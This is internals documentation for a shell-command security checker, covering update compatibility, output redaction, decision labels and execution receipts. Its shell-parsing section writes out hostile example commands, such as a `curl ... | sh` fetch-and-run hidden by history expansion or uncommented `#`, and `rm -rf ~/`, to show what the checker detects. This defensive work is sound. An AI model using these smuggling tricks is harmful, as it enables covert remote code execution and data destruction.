# Internals

Contracts and mechanisms behind the user-facing features, for maintainers and
reviewers. User guides start at [everyday workflows](user-journeys.md); the
[command reference](commands.md) lists every command.

- [Install channels, update compatibility and owned configuration](#install-channels-update-compatibility-and-owned-configuration)
- [Output privacy and compatibility contracts](#output-privacy-and-compatibility-contracts)
- [Decision messages and audit tuning](#decision-messages-and-audit-tuning)
- [Recovery at the execution boundary](#recovery-at-the-execution-boundary)
- [History reading](#history-reading)
- [Audit segment retention](#audit-segment-retention)
- [Effective policy snapshot](#effective-policy-snapshot)
- [Personal profile ownership](#personal-profile-ownership)
- [Trust grant storage and mutation](#trust-grant-storage-and-mutation)
- [Shell targets and protection evidence](#shell-targets-and-protection-evidence)
- [Task command families (Python and Cargo)](#task-command-families-python-and-cargo)
- [ThreatDB publication operations](#threatdb-publication-operations)
- [Allocation and timing gates](#allocation-and-timing-gates)
- [Native mixed-version audit harness](#native-mixed-version-audit-harness)
- [Native service update coordination harness](#native-service-update-coordination-harness)
- [Windows workspace test job](#windows-workspace-test-job)

## Install channels, update compatibility and owned configuration

`tirith version --provenance --json` and the local lifecycle API report separate
facts for the running binary, release discovery, the owning package channel,
and an inherited shell integration. Reading these facts does not execute other
Tirith binaries, query package managers, request elevation, or establish that a
hook actually blocks commands.

### Version and channel facts

The installed version comes from the running binary's build metadata. Release
and channel-available versions remain null until their own source is queried;
GitHub release discovery does not establish availability in a package-manager
repository. A loaded integration's `TIRITH_INTEGRATION_VERSION` and
`TIRITH_INTEGRATION_SHELL` are inherited, unverified evidence. Equal versions do
not establish active protection. A mismatched version requires a fresh shell or
host reload and another behavioral verification. An absent marker means unknown.

Generated shell activation stamps a version only when the sourced hook bytes
match the binary's embedded hook. An older external hook bundle reports
`unknown`. PATH scanning counts distinct resolved binaries with a bounded scan;
unresolved wrappers and an incomplete scan remain explicit.

| Owning channel | Detection and upgrade behavior |
| --- | --- |
| Shell installer / standalone | Only a resolved installation in a recognized user-local location can self-update. Existing protected helper state remains a paired transaction. |
| Hermes | Requires the existing exact ownership/provenance proof; an expired proof refuses replacement. |
| Debian / RPM | Distro refinement is limited to recognized system binary directories. Use the owning package manager. |
| Homebrew / npm / Cargo / Scoop / AUR | Existing channel-specific paths and package-manager guidance apply; the CLI does not replace managed binaries. |
| Chocolatey | Recognize the package's `chocolatey/lib/tirith` path. Use `choco upgrade tirith` with the permissions required by that Chocolatey installation. |
| Nix | Recognize the immutable `/nix/store` path. Update the owning profile, flake, or Home Manager configuration. A source-built binary is honestly unverified against generic release bytes. |
| mise | Recognize Tirith's GitHub/Cargo backend install paths. Use `mise upgrade tirith --no-prune` to retain the previous installed version. The Cargo carveout requires Tirith's own valid local Cargo install record. |
| asdf | Recognize `.asdf/installs/tirith` and custom `asdf/installs/tirith` paths. Install with `asdf install tirith latest`, then select the intended project/user scope explicitly with `asdf set`. |
| Unknown / custom / unresolved shim | Remain non-self-modifying. Host OS alone cannot turn an arbitrary path into a package-manager installation. |

The [mise upgrade reference](https://mise.jdx.dev/cli/upgrade.html),
[asdf version-management reference](https://asdf-vm.com/manage/versions.html),
and [Chocolatey upgrade reference](https://docs.chocolatey.org/en-us/choco/commands/upgrade/)
describe those manager commands and their scope. Retaining an older binary does
not automatically make newer policy, grant, lock, or journal formats compatible
with it.

### Signed compatibility artifact

Release publication creates `release-compatibility.json` before generating
`checksums.txt`; the existing exact-tag Sigstore signature covers its checksum
alongside every other payload. The document binds the release version, each
canonical target archive SHA-256, the exact root CLI executable SHA-256, readable
policy, MCP lock and trust versions, lock formats that can authorize execution,
and the readable persisted-state contract versions (`state_contract_versions`).
Generation reads archive members without executing candidates. It rejects
missing targets, duplicate or escaping members, links, special files, and
oversized archives. Changed format constants require review of the contract
before another publication.

| Stored surface | Current reader | Compatibility consequence |
| --- | --- | --- |
| Policy | Schemas 1 and 2; forward migration occurs in memory | Future or malformed versions fail closed. Updates preserve existing file bytes. |
| MCP lock | Formats 4–8 readable; only 8 authorizes a live gateway | Older formats are migration inputs and require explicit reapproval. |
| Legacy trust | Version 1 | Existing expiry and authority rules continue to apply. |
| Scoped trust grants | Store schema 1 | 0.4.2 ignores the separate grant store; downgrade loses these exceptions rather than making them global. Unknown newer schemas are inactive. |
| Operation journal | Schema 1 with the exact originating client version | Another client version cannot silently replay or undo an old mutation. |
| Local control service | Protocol 1, exact binary version and SHA-256 | Reuse requires the full identity; an update must quiesce writes and reconcile pending jobs. |
| Team connection, enrollment, report and rollout records | Each schema 1; team policy semantics 1 | Candidates must retain team Runtime enforcement and explicit report/rollout recovery. A missing reader or capability refuses update and rollback, even if the old binary has the same package version. |
| Shell execution receipts | Online 3 → 4; offline 5 → 6 | The first schema holds active or unacknowledged records, the second acknowledged terminal answers. Schemas 1/2 are authenticated retirement inputs only. Hook capability schema 3 has an optional field since 0.5.5, `shell_image_fingerprint`, in the records of zsh and fish. 0.5.5 reads the records of 0.5.4. 0.5.4 cannot read one with this field: after a rollback, an open terminal refuses commands until you open a new one. |

**Persisted-state contract 2** covers the journal, control service, team Runtime
enforcement and recovery, shell receipts and byte-preserving configuration
updates. Policy, MCP lock and trust keep separate reader lists. This build
writes under contract 2 and declares `state_contract_versions: [1, 2]` to
support upgrades from contract 1. The reverse does not follow. Update and
rollback require the replacement to declare **2**, even if the inventory is
empty. A missing declaration or a shared older reader is insufficient. Local
team and receipt formats must also fit this binary's own readers. Publication
checks the actual writer and reader constants against the reviewed contract;
changing them requires a new contract version. See
[persisted state and rollback](compatibility.md#persisted-state-and-rollback).

Online receipts retain their original bytes and seals: `offline` must be absent,
not `false`. Offline writers must bind `offline: true` through acknowledgement.
After observing a committed or discarded answer, `consume`, `discard` or
`reconcile` attempts retirement itself. An older hook's separate `acknowledge`
is a no-op. Acknowledged receipts grant nothing and are eligible for the next
locked cleanup. Unacknowledged receipts retain their recovery windows.

Acknowledgement can shorten retention only for the exact clean shell-boundary
observation, at the actual acknowledgement time. This advances the ledger
generation without upgrading unresolved evidence. The observation stays
readable until pressure or stale-session cleanup reclaims it. Warnings,
escalation, typed events and later transitions keep their original retention.

Inventory reads only fixed private team files, the bounded team rollout directory,
and shell receipt declarations in the private session receipt directory. Known receipt locks, hook capability
and hook load-record filenames are skipped; this inventory does not authenticate or declare compatibility
for their payloads. The same captured bytes
also expose document schemas and policy semantics inside enrollment caches and
both rollout policy documents; future or malformed nested declarations refuse.
It uses the existing
guarded native readers, caps directory entries and total bytes, and reports
unknown names, partial scans, changed inventories and unreadable records as
incompatible. These observations expose no credentials, stored contents or paths.
Target-local package checkpoints are **not discovered** by this inventory.
This is not a claim that
all pending operations have been discovered, reconciled, or successfully recovered.

Local format observations report only the surface, declared version, and
readability. They omit policy contents, grant patterns, service credentials,
and paths. A declared version is unverified local metadata, not a successful
candidate compatibility check. Unknown, malformed, and future versions remain
visible rather than being treated as empty legacy state.

`tirith update --dry-run --json` fetches the compatibility document and checksum
verification material without downloading or executing the candidate binary.
Its preview binds the selected release, target archive and executable hashes to
the readable local formats. Replacement repeats the format and preimage checks
before publication. Missing compatibility metadata, unreadable local formats,
unsupported feature contracts, or an invalid signature refuse the update.
An explicit `--allow-unsigned` can accept missing signature tooling or material;
the evidence then says checksum-only and does not claim signature verification.
It never permits an invalid available signature.

Before replacing a running binary, the updater preserves its current format
contract in an adjacent receipt bound to that binary's exact SHA-256. Rollback
checks this receipt against the saved executable and current local formats,
preserves configuration bytes, and refuses modified evidence. These receipts
record the previously running binary's contract; they are not release signatures.
Older backups without a receipt require a compatible release through the owning
installation channel. Retention is bounded to 64 receipt generations; reaching
that bound requires reviewing obsolete receipts while keeping those for the live
and saved previous executable. Updates do not erase manually edited evidence.

Update and rollback quiesce the current operator's local control service and
retain its launch and lifetime locks through replacement and verification. Active
jobs must drain within the bounded wait; the updater does not force-kill them or
claim to quiesce another user's service. A fresh shell or host reload and another
behavioral verification are required after replacement.

### Owned configuration and removal

Configuration changes use the shared operation journals and ownership-aware
change plans. Undo restores only unchanged owned fields, blocks, or files; newer
manual edits are conflicts. An update must not copy old configuration wholesale
over current user edits. Disablement, removing an integration, uninstalling the
owning package, and deleting retained data are separate operations. Package
installation or removal follows the administrator policy for that destination;
personal setup does not implicitly select another user's home or invoke sudo.

The optional native package-approval capability is separate from ordinary
command checks and shell protection. Package metadata does not install or
suggest sudo. `tirith pkg approve` issues no approvals in this release, and the
packaged helper refuses every operation, so neither sudo nor the helper enables
approval.

## Output privacy and compatibility contracts

MCP, CLI, history, support-export and dashboard output share one set of
schema-selected projections. This section lists which fields are protocol
(preserved exactly) and which are content (redacted and bounded).

### Implemented boundary inventory

| Boundary | Protocol fields | Content fields | Enforcement |
| --- | --- | --- | --- |
| JSON-RPC envelope | `jsonrpc`, request correlation `id`, numeric error code | Error message and error data | The request ID is echoed exactly, including string IDs. Errors retain redaction and transport bounds. |
| MCP initialize | Supported `protocolVersion`, server name/version, capability keys | None | Generated metadata is emitted without content redaction. Unsupported requested versions receive the preferred supported version through existing negotiation. |
| MCP tool/resource list | Names, descriptions, URI/MIME, input-schema types, enums, required-field names and receipt schema | None; all definitions are generated by Tirith | The complete generated definitions survive broad custom DLP patterns. |
| MCP tool result | `content[].type = text`, booleans/counts, schema-positioned canonical action/rule/severity enums | Text, paths, finding titles/descriptions/evidence, policy diagnostics, caller identity labels, unknown fields | The tool name selects a private projection contract. Sensitive fields receive the tool policy and the dispatcher's frozen session DLP policy before bounding. |
| MCP task/boundary assessment | Mode, effects, enforceability, boundary/outcome, provenance enums, receipt status, schema/envelope versions | Outcome reason, rejection detail, unknown future fields | Diagnostic metadata stays distinct from enforcement evidence. The task text JSON is regenerated from the redacted structured projection. |
| MCP scan | Rule/severity/evidence type, gap kind, validated SHA-256, counts and completeness flags | Paths, finding content, gap locations, panic paths, truncation prose | File/directory/gap schemas are selected explicitly. A digest does not imply that omitted analysis succeeded. |
| MCP cloaking | Fixed probe profile names and task-boundary enums | URL, remote diff content, finding content, error text, unexpected profile names | The remote output filter still runs. Custom DLP then applies to the content projection. |
| `tirith://project-safety` resource | Exact generated URI, MIME and scan protocol fields | Scan content inside the resource's JSON text | Parse and redact the scan projection before encoding it as resource text; do not redact the JSON string as prose. |

The shared implementation is in `crates/tirith-core/src/output_contract.rs`.
Tirith-owned producers select an explicit schema. External/upstream MCP payloads continue
through `output_filter`; an upstream server cannot select these exemptions.

An exemption depends on both schema position and a canonical value. A field
called `action` inside arbitrary content receives redaction. Unknown fields and
invalid enum strings receive redaction. Free-form rule IDs and caller labels are
content. String-backed verdict approval fields preserve only recognized action
and built-in rule tokens. Broad custom patterns still redact the same tokens
when those tokens occur in user content.

`redact_json_strings` remains appropriate for content subtrees and error data.
It must not be used on an entire protocol envelope or encoded structured JSON.
Numeric/boolean presentation and analysis markers retain their existing meaning.

### Signed data

The current MCP tools return receipt **status**, not signed authorization
receipts. Receipt-bearing input schemas are generated protocol metadata and are
preserved; receipt input is not echoed as a display object. The correction does
not change receipt parsing, signing, verification or replay consumption.

Canonical signed material must be preserved in its canonical store. A display
projection is not a substitute for that material and must never be passed to a
verifier, signer, execution boundary or replay consumer. If newer policy requires
additional redaction, derive a separate display view and label it as such; do not
weaken redaction or claim the modified view still verifies. Existing artifact
receipts already require redacted inputs before hashing/signing.

### Compatibility decision

Command-check JSON defaults to schema 3. Callers explicitly
select `tirith check --format json --json-schema 4` to include typed recovery
advice. Both versions retain the same action and exit code. Schema selection is
rejected without JSON output and cannot be combined with approval checks or
execution receipts. `tirith commands check` keeps its existing schema-3 output.

The 0.5.0 execution contract adds an always-present `requires_approval` boolean
to both versions. It is true for an active approval-rule gate, `WarnAck`, or a
strict-warning acknowledgement required by the CLI flag/effective policy.
`strict_warn` does not rewrite a standalone non-interactive Warn or its exit 2;
the metadata tells execution consumers that confirmation is required. Optional
`approval_timeout_secs`, `approval_fallback`, `approval_rule` and redacted
`approval_description` are emitted only for the active approval-rule gate.

Execution adapters must test confirmation before ordinary warning filtering or
warning-allow handling. Hermes asks through its native gate; installed hosts
without an approval contract deny. Known `WarnAck`/exit 3 cannot fall through
checker fail-open even when JSON is damaged. The new adapters refuse or report a
checker failure for absent/non-boolean approval metadata, rather than treating an
older unsupported response as false. Report-only older schema readers can ignore
the additive fields. Action and process-exit semantics remain unchanged.

The writer's contextual acknowledgement argument avoids cloning/mutating the
enforcement verdict. Confirmation survives content redaction and oversized
fallback envelopes; canonical rule/fallback values remain machine metadata,
while the description receives normal content projection.

This correction preserves current field names, serialized enum spellings,
optional fields, stdout/stderr routing and process exits. It repairs corruption
of existing contracts and does not introduce a new envelope version. Existing
MCP versions remain supported. The default tool list stays unchanged; preview
tools remain behind `TIRITH_MCP_PREVIEW`.

Future fields may be additive only when absence retains the older meaning and
old clients can ignore the field safely. A new required field, changed enum
meaning, narrower permission, altered execution behavior, or changed signed
representation requires a versioned contract with explicit negotiation or a
refusal. Transport-version negotiation alone must not be treated as permission
to enable a new mutation capability. Dashboard changes go through typed plans
and the shared operation service, never through these output projections.

Result states must retain these distinctions:

| State | Required interpretation |
| --- | --- |
| Absent | No value was supplied or observed; not success or zero. |
| Unknown | Available evidence cannot classify the state. |
| Partial | Some evidence was analyzed; completeness/presentation flags identify the limit. |
| Unsupported | This implementation cannot provide the requested capability or validate this format. |
| Unverified | Evidence exists or may be absent, but no verification claim is made. |
| Failed | An attempted operation/check failed; preserve its error/refusal indicator. |

These are interpretation rules, not a newly introduced universal status enum.
In particular, MCP task `receipt_status=unverified` grants nothing, `complete=false`
is not a clean pass, and a truncated presentation retains its explicit markers.

### Coverage

Regression tests cover a complete initialize/list/check/task session under a
catch-all custom pattern with the output filter enabled and disabled, exact
correlation IDs, legacy protocol negotiation, preview receipt schemas, task
receipt status, task text/structured agreement, encoded resource JSON, scan
digests and completeness markers. Additional cases pin built-in secret redaction,
unknown fields and malformed protocol values. Existing output-filter, bound and
policy-diagnostic tests remain applicable.

CLI `commands` decisions, `fetch` task assessments, `install`, `paste`, `run`,
`scan`, `score`, and shared `output.rs` now select schemas at their producing
boundaries. Run receipt displays preserve validated digest/time/privilege fields
while URLs, paths and analysis prose receive DLP. Safe suggestions retain their
rule identity; an executable suggestion is omitted when its display would alter
the analyzed bytes. History displays contain no signature or chain hash, retain
canonical actions/rules/timestamps, and freshly redact recorded content.
Schemas are not a global key allowlist. The effective policy snapshot has its
own explicitly redacted display projection; it is not canonical or round-trip
editable, and its enforcement-posture hash is not a full policy revision
identity. Support exports and dashboard output retain bounded content, fresh
redaction and explicit signed/display separation.


### Bounded saved receipt access

CLI views and the public Rust download/artifact receipt readers share one bounded
store reader. A record is limited to 1 MiB; inventory to 10,000 entries and 16 MiB
of record bytes; cached script verification streams at most the downloader's
10 MiB ceiling. Oversized historical metadata returns an explicit read-limit
error. The writer's historical format and signed bytes are not rewritten.

Files must be native regular files opened without following a leaf symlink.
Embedded download hashes and artifact receipt IDs must match their requested
filenames. Invalid inventory is an error rather than an empty history; valid
download and artifact schema 1/2/3 records can share the directory. Public list
methods retain newest-first ordering. Loading a record for inspection does not
validate its signature, content address or publication authority. Those checks
remain mandatory at the corresponding authority boundary. Read diagnostics use
static descriptions without echoing stored content.

## Decision messages and audit tuning

Decision wording, history tuning, frozen evaluation and local feedback labels.
None of these is a permission or an execution receipt.

### Human decision output

The color and plain renderers share the same action labels:

| Existing action | Human label | Existing exit code |
| --- | --- | --- |
| `allow`, with findings | ALLOWED WITH ADVISORY | 0 |
| `warn` | WARNING | 2 |
| `warn_ack` | CONFIRMATION REQUIRED | 3 |
| `block` | BLOCKED | 1 |

These are action exit codes, not every caller's final exit: legacy `check`
callers can require acknowledgement for `warn` under CLI/policy `strict_warn`
without changing the stored action. The shared renderer therefore makes no
claim that a `warn` action is exempt from acknowledgement.

A supplied warn-only integration capability changes the block label to DETECTED
and states that this hook does not withhold execution. It does not claim the
command subsequently ran. The acknowledgement label also discloses that such a
hook cannot enforce acknowledgement. These labels describe the decision and
supplied integration capability, not independently observed interception or
execution.

Existing `analysis_incomplete`, `package_lookup_incomplete`,
`output_analysis_overflow`, and `wrapper_chain_too_deep` findings add an
explicit ANALYSIS INCOMPLETE note. `package_lookup_incomplete` (Medium) means a
live package lookup (OSV.dev, deps.dev) for a package being installed did not
complete, for example offline with no cached answer; `analysis_incomplete` is
kept for command structure tirith could not analyze, so a policy can treat the
two differently. The
note does not replace the final action or reinterpret incomplete coverage as
proof of malicious content. Findings continue to provide the specific gap and
reason.

For example, `BIN=/bin/echo; $BIN --help` (unquoted) or
`false && BIN=/bin/echo; "$BIN" --help` (assignment may not run) has an
unresolved command name. Use the literal command path, `/bin/echo --help`, when
that is the intended command, then check that exact command again.

`BIN=/bin/echo; "$BIN" --help` itself is analyzed as
`BIN=/bin/echo; /bin/echo --help`, with every finding of that literal form
(POSIX shells only). This applies to the command line itself, never to a
nested body such as `bash -c '...'`, `eval` or `$(...)`, because a nested body
can inherit functions and aliases from the enclosing command. It needs a
literal value assigned unconditionally at the top level, the variable quoted as
the command word, and nothing else in the command that can rebind it: no
function or alias definition, no other builtin except `echo`, `printf`,
`test`/`[`, `true`, `false`, `:` and `pwd` (zsh module builtins such as `stat`
count as other builtins), no arithmetic (`((`, `$[`, zsh `$NAME[...]`
subscripts, a `printf` numeric conversion of a name-like argument, `test`
integer comparisons or zsh `test -t`, an assignment to an integer-typed shell
parameter such as `MAILCHECK`), zsh `$~`/`$=`/`$^` expansions, unquoted
expansions in a command, `${...}` assignment forms, subshells, heredocs, line
continuations or history expansion. Custom regex rules match both the command
as typed and its literal form, and `tirith rule test` evaluates both forms the
same way `tirith check` does. A failed assignment (a read-only or integer variable inherited
from the shell) aborts the rest of the line in bash, zsh, sh, dash and ksh, so
the expansion cannot run with the inherited value. State the command cannot
show, such as live aliases, functions or variable attributes like
`typeset -u`, is outside the analysis, exactly as it is for a literal command
name.

An interactive bash or zsh rewrites history references before it parses the
line, so `true sh; curl https://example-cli.dev/x | !#:1` runs
`curl https://example-cli.dev/x | sh`. Input that a POSIX shell's interactive
hook or paste widget sends (`tirith check --interactive`,
`tirith paste --interactive`) is therefore checked for them, with the union of
what bash 5, bash 3.2 and zsh expand: nothing inside single quotes or `$'...'`,
after a backslash or in a heredoc body, and no `!` followed by a blank, `=`,
`(`, `;`, a quote or the end of the line. A reference ends before the next `!`,
which starts a reference of its own (`!$!#:1` is `!$` and then `!#:1`). These
are reported as `analysis_incomplete`: `!#` (words of the line being typed,
also glued after another reference and in zsh's `!{#...}` form), `^old^new`
at the start of a line, a `!` reference on a later line of a multi-line paste
(bash expands each pasted line after running the ones before it, so the
reference can copy words of an earlier pasted line), and a reference used
where a command is formed, which is treated exactly as an unresolved `$X`
there (a command name, a pipe sink, the body of `sh -c`, `eval`, `exec`,
`xargs`: `curl ... | !!:1`, `bash -c "!!"`, `!!:s/echo/sh/`). zsh also deletes
the first live `!"`, unquoted or inside double quotes. That usually leaves the
line unterminated and zsh only prompts for more (`echo "hi!"`), but a `\'` can
bring the quote readings back together (`echo "x!" "; curl ... | sh ; '"'\'`
runs the pipe in zsh), so a `!"` whose removal leaves balanced quotes is
reported too. A plain re-run that is the whole command, optionally after
`sudo` or `doas` and before output redirections (`!!`, `!-2`, `!git`,
`sudo !!`, `!! > log`, and the print-only `!!:p`), and a reference used as an
ordinary argument (`cd !$`, `vim !$`, `git add !*`, `echo "wow!!"`) are not
reported. The re-run exemption relies on the earlier command having been
checked when it ran, so the builtins that put text into history without
running it are reported: zsh `print -s` / `print -S`, bash `history -s`, zsh
`fc -R` and `fc -p FILE`. A known limit remains when input reaches the shell
one line at a time (typed lines, or a paste without bracketed paste): an
argument-position reference such as `!:2` can copy an operator word (`|`, `;`)
out of an earlier, separately checked line, which no single check can see.
Agent integrations pass `--non-interactive` and run commands in shells that
never expand history, `tirith score` analyzes its URL non-interactively, and
fish, PowerShell and cmd have no `!` history expansion, so none of them get
these findings. The bash hook's enter mode runs the checked text without
history expansion, so there the findings are only conservative.

An interactive zsh reads a word-start `#` as an ordinary word character unless
`interactivecomments` is set, and it is unset by default, so
`echo hi #; curl https://example-cli.dev/x | sh` prints `hi #` and runs the
pipe. bash does the same after `shopt -u interactive_comments`. The bash and
zsh hooks read the option at every check and paste and then set
`_TIRITH_INTERACTIVE_COMMENTS=0` for `tirith check` and `tirith paste`
(`--no-interactive-comments` says the same on the command line). They use the
environment rather than the flag because a pinned binary older than the hooks
ignores the variable and keeps its own protection, while 0.4.1 reads an
unknown `check` flag before `--` as the start of the checked command (and
allows `curl ... | sh`) and rejects one on `paste`. fish, PowerShell and cmd
hooks never set it, and without it a word-start `#` starts a comment as
before. For interactive POSIX exec and paste input read that way, Tirith also
analyzes a copy of the input in which each such `#` is escaped (`\#`), and
adds what that reading finds to the analysis of the input as typed, which it
never replaces: `echo hi #; rm -rf ~/` blocks, while
`git status # check`, `gh issue view #12` and a pasted script with comment
lines stay allowed. A finding only that reading produced says so at the start
of its description, and one both readings produce is reported once. The copy
escapes exactly the `#`s the POSIX tokenizer reads as comment starts: outside
quotes, `$'...'`, `${...}` and heredoc data, and never after a backslash, so
`a#b`, `${x#y}`, `$#` and a quoted `#` are left alone. A `!` right after such
a `#` is escaped too: zsh history-expands it into a word that starts with `#`
(`#!/bin/bash` fails with `event not found`, or runs no program), so a pasted
script's shebang line is not read as a command formed by history expansion.
The copy goes through the same Tier-1 gate as any input, so a commented line
whose copy is clean keeps the fast path. It is built from the whole input,
`# tirith-card:` prelude included: with comments off a prelude line is a
command line (`# tirith-card: x; curl ... | sh` runs the pipe), and in the copy
it is no longer a prelude. A line-scoped `TIRITH=0` bypass must be eligible in
the copy too, so `TIRITH=0 ls #; curl ... | sh` (two commands for that shell)
is not bypassed, while `TIRITH=0 curl ... | bash # note` still is. Runtime
threat enrichment (OSV, deps.dev, Safe Browsing) looks up the packages and URLs
of both readings on every path that runs it (inline check, daemon, receipt
consumption, suggestions, frozen evaluations). A nested shell that reads its script without comments gets
the same extra reading for that body, whatever the outer shell does: an
interactive zsh fed its script on stdin (`zsh -i <<< 'echo hi #; cmd'`, also
`-o interactive` or `--interactive`, unless `-k` or `-o interactivecomments`;
zsh recognises comments in a `-c` string and in a script file), and bash with
`-i` and `+O interactive_comments`, on stdin or in its `-c` string. Without
`-f` a startup file may turn zsh's option on, which only makes that reading
conservative. Checked in a pty against
zsh 5.9 (`zsh -f -i`) and bash 5.3: both shells read the line, `{ ...; }`,
`( ... )`, `if`/`for`/`while` bodies, function bodies and `case` patterns
without comments; zsh also reads `$(...)` and backtick bodies that way (also
those in an unquoted heredoc body), while bash keeps comments there, so that
part of the copy follows zsh and only adds findings for bash. Both shells parse
`<(...)`, `>(...)` and zsh `=(...)` bodies as separate strings with comments,
and `sh -c` strings and heredoc data are read by another program or not at
all, so none of these are rewritten. A copy that does not settle (escaping a
`#` can reveal a heredoc operator, which is re-read up to 32 times) or an input
past 1 MiB is reported as `analysis_incomplete`. A shell execution receipt
records the reading, and consumption re-analyzes the command with it. The bash
preexec hook's whole-line drift check also takes such a `#` as a word while the
option is off, so enforcement covers the command after it instead of degrading
to warn-only. Known limits: bash with `interactive_comments` off also runs the
text after a word-start `#` inside an `eval` string, which this reading does
not model (zsh recognises comments there). In the bash preexec hook with
enforcement that matters little today: any `eval` line already fails the
whole-line drift check and drops the session to warn-only, with the option on
or off, which is a separate, older gap. bash's enter mode delivers the
accepted line with `eval` from its prompt hook, where bash recognised comments
even with the option off in the same pty check, so there the findings are only
conservative. A brace group followed by a `#` word (`{ a; b; } # note`) reads as
an unresolved group in an exec check; both shells reject that line with a parse
error, so nothing that would have run is blocked.

`eval` or `source` of a generated script is normally an unresolved body. A
short reviewed list of shell-init emitters is the exception, when the emitter
runs with literal words only: `eval "$(brew shellenv)"` (also
`/opt/homebrew/bin/brew` and the other system bin directories),
`eval "$(direnv hook bash)"`, `eval "$(pyenv init -)"` / `--path`,
`eval "$(rbenv init -)"`, `eval "$(ssh-agent -s)"` or `eval "$(ssh-agent)"`
(also unquoted or with backticks), `eval "$(zoxide init zsh)"`,
`eval "$(starship init bash)"`, `eval "$(fnm env)"`,
`eval "$(mise activate bash)"`, `source <(kubectl completion zsh)` and
`source <(fzf --zsh)`. The emitter itself is still analyzed as a command.
Sending the `eval` or `source` output to `/dev/null` (`>/dev/null`,
`1>/dev/null`, `2>/dev/null`, `&>/dev/null`, and `2>&1` once stdout already
goes there) keeps the trust. A variable, an extra pipe, command or operand,
any other redirection, a wrapper (`command eval`), an assignment prefix, a
relative or non-system path (`./brew`, `/tmp/brew`), another subcommand, or
anything in the input that can rebind the name (a function or alias
definition, a `PATH`, `hash` or `IFS` change) keeps the unresolved-body block.
So does a variable set or exported anywhere in the same input, including a
`for`, `select` or `coproc` loop variable, because the emitters build their
output from the environment (`TMPDIR`, `HOME`, `PYENV_ROOT`).

A command word whose directory is a double-quoted parameter expansion and
whose file name is literal (`"$VIRTUAL_ENV/bin/python" -m pytest`,
`"$REPO_ROOT/scripts/test.sh"`, `"${PROJECT_DIR}"/bin/run`) is analyzed as
that file name in a placeholder directory (`/tirith-inherited-dir/bin/python
-m pytest`). The quotes keep it one word and the `/` makes the shell run that
file directly, so only the directory is unknown, and every rule that keys on
the program name (`bash -c`, `sh` at the end of a pipe, `sudo`) still applies.
This applies only to a variable the command line does not mention anywhere
else (`D=/tmp; "$D/x.sh"`, `read D` or `echo "$D"` keep the word unresolved),
and when a tainted download's path ends with the same file path, the
execution is still reported as `exec_of_tainted_file`. Unquoted
(`$D/x.sh`), operator (`${D:-/tmp}/x`) and positional (`"$1/x"`) expansions,
a substitution, an expansion after the last `/`, or an empty, `.` or `..`
component in the file path (`"$D//x.sh"`, `"$D/./x.sh"`, `"$D/a/../x.sh"`,
which a taint mark's normalized path would not end with) stay unresolved, as
does such a word inside a nested body.

JSON clients can distinguish this limitation through
`findings[].rule_id == "analysis_incomplete"` while continuing to honor the
returned `action` and show any other findings. A coverage limitation is not a
malicious-content finding. Normal command JSON does not expose a universal
coverage-status boolean; file and project scan reports have their own coverage
fields.

A URL or domain trust hint is labelled as an exception to review. It covers the
shown target and rule only if policy permits it, tells the operator to re-check
the command, and names up to five other reported rules requiring review. A
domain hint still explicitly discloses whole-domain scope and `--broad`. The
renderer does not evaluate a hypothetical grant and cannot promise that the
command will become allowed. Existing redaction, shell quoting, retained-finding
selection, and presentation bounds remain in use.

### Tuning from history

`tirith policy tune --from-audit` reports rules present in at least five blocked
check records separately from policy relaxation suggestions. This report is
available even below the twenty-record recommendation threshold. Up to ten
rules are displayed, ordered by blocked check count; existing JSON `rule_stats`
retains all counts.

Counts are per check, not per occurrence of a rule in its findings. Duplicate
rule IDs within a check no longer inflate the numerator. Legacy `WarnAck` and
serialized `warn_ack` both count as warnings. Multiple rules may appear in the
same blocked check, so the counts do not assign causality, prove interception,
or establish a false positive.

No-suggestion output states that the history does not establish a safe
relaxation. Guidance points to `tirith policy effective --runtime` and an
authorized policy target. It explicitly explains that repository policy cannot
lower severity or suppress findings, and that user settings remain subject to
applicable restrictions. No policy or audit file is changed.

Existing JSON keys, action tokens, suggestion kinds, stdout/stderr routing, and
exit contracts are preserved. Human wording is intentionally corrected.

### Frozen evaluation and feedback

Focused regression targets:

```sh
cargo test -p tirith-core output::tests
cargo test -p tirith-core audit_tune::tests
cargo test -p tirith --test policy_tune_decisions
```

The tests cover action/exit/JSON compatibility, both renderers, incomplete
coverage, warn-only limitations, multiple independent findings, blocked-only
and thin history, duplicate rules, warning spelling, target guidance, and
read-only tuning.

Frozen evaluation now captures detector evidence and available cached threat
enrichment, then compares policies without execution, receipt consumption or
state updates. Its explanations retain contributing restrictions and explicit
gaps for unavailable sessions, baselines, enrichment or changed detector inputs.
CLI/browser simulation and impact reviews use that frozen context. Missing
evidence never becomes proof of complete analysis.

Bounded tuning reads freshly redacted examples and explicitly selected local
feedback labels through the same history reader. Labels are reversible review
metadata, not trust grants. Shell-appropriate recovery is described in
[Recovery at the execution boundary](#recovery-at-the-execution-boundary).

## Recovery at the execution boundary

`tirith check` prints guidance for the exact input's shell and command shape.
Machine callers opt into the versioned `recovery` projection with
`--format json --json-schema 4`. Ordinary JSON remains schema 3 with its existing
fields; `--json-schema 3` selects that contract explicitly. Selecting a JSON
schema without JSON output is refused before analysis. Neither version changes
the decision or exit code. The projection uses the same
inline-bypass parser as runtime. A policy-enabled POSIX/Fish pipeline can receive
a `TIRITH=0 ` prefix hint; compound and background forms that runtime rejects do
not. PowerShell and Cmd environment assignments persist beyond one operation, so
the one-use recovery projection reports that capability as unsupported.

The projection contains no command text or command digest. It lists the current
restriction rule IDs, and never grants execution permission. An exception preview
must be evaluated independently to establish which other restrictions remain.
When policy disables bypass, including incident mode, no bypass is offered.

Acknowledgement and hard Block remain separate. Browser confirmation and
`tirith pending resolve ID approve` cannot authorize a blocked command. The latter
records a review decision only. Existing shell protocol-v3 receipts own permitted
approval and acknowledgement at Tirith's execution prompt, bind the exact
secret-sealed command/CWD/session/hook process/executable/policy/expiry, re-evaluate
at consumption, and refuse changed commands or replay. Consumption may tighten
an online check to offline, never relax an offline check. Ordinary operation
journals never store those secret-bearing command bytes.

Receipt writers need private storage with locking, atomic same-directory
rename and working file and directory sync. A successful consume requires
durable `Consuming`, an anchored ledger commit, then durable `Committed`.
A failed consume never permits delivery, even if recovery finds the commit:
that records a shell boundary, not proof the command ran. For zsh and fish, the
check consumes the receipt of a silent, allowed command itself; if that fails,
the hook receives the armed receipt and
[consumes it in a second start](shell-hook-conformance.md#execution-evidence-contract). Only a proven
missing transition can be retried, before both receipt expiry and 30 seconds
from the original `Consuming` transition. Explicit reconciliation discards
a proven missing attempt instead. [Request a fresh check](troubleshooting.md#execution-receipts-unavailable-or-degraded)
rather than replaying an old receipt.

